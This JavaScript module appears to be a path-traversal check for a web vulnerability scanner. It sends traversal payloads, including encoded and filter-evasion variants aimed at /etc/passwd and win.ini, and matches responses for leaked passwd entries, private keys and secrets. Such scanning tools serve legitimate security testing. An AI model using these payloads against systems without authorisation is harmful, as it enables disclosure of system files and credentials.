'use strict';

const MARKERS = [
  { re: /root:[x*]:0:0:/, label: 'Linux /etc/passwd' },
  { re: /\[extensions\]/i, label: 'Windows win.ini' },
  { re: /\[fonts\]/i, label: 'Windows win.ini [fonts]' },
  { re: /PermitRootLogin\s+(yes|no|prohibit-password)/i, label: 'sshd_config' },
  { re: /BEGIN (OPENSSH|RSA|EC) PRIVATE KEY/, label: 'private key material' },
  { re: /^\s*(server_name|listen|root)\s+\S+/m, label: 'nginx/apache config' },
  { re: /APP_ENV=|DB_PASSWORD=|SECRET_KEY=/i, label: 'process environment' },
];

module.exports = {
  id: 'lfi-traversal',
  name: 'Local file inclusion / path traversal',
  category: 'Injection',
  severity: 'High',
  description: 'Feeds traversal payloads into a file parameter and looks for known file markers. Includes the encoded and filter-evasion variants that slip past a single strip or decode pass.',
  tags: ['lfi', 'traversal', 'file-read'],
  params: [
    { name: 'path', label: 'Endpoint path', default: '/lfi', placeholder: '/download' },
    { name: 'param', label: 'Parameter', default: 'file', placeholder: 'file' },
  ],
  async run(ctx) {
    const path = String(ctx.params.path || '/lfi');
    const param = String(ctx.params.param || 'file');
    const payloads = [
      '../../../../etc/passwd',
      '....//....//....//etc/passwd',
      '..%2f..%2f..%2f..%2fetc%2fpasswd',
      '../../../../windows/win.ini',
      '/etc/passwd',
      '..%252f..%252f..%252fetc%252fpasswd',
    ];
    for (const payload of payloads) {
      const url = `${path}${path.includes('?') ? '&' : '?'}${encodeURIComponent(param)}=${encodeURIComponent(payload)}`;
      const res = await ctx.http(url);
      if (!res.ok) { ctx.log(`${payload}: ${res.error}`); continue; }
      const hit = MARKERS.find((marker) => marker.re.test(res.body));
      ctx.log(`${payload} → ${res.status}${hit ? ` · ${hit.label}` : ''}`);
      if (!hit) continue;
      ctx.finding({
        severity: 'High',
        title: `Path traversal in "${param}" (${hit.label})`,
        endpoint: res.url,
        param,
        payload,
        confidence: 'confirmed',
        evidence: { status: res.status, marker: hit.label, sample: String(res.body).slice(0, 500) },
      });
      return;
    }
  },
};
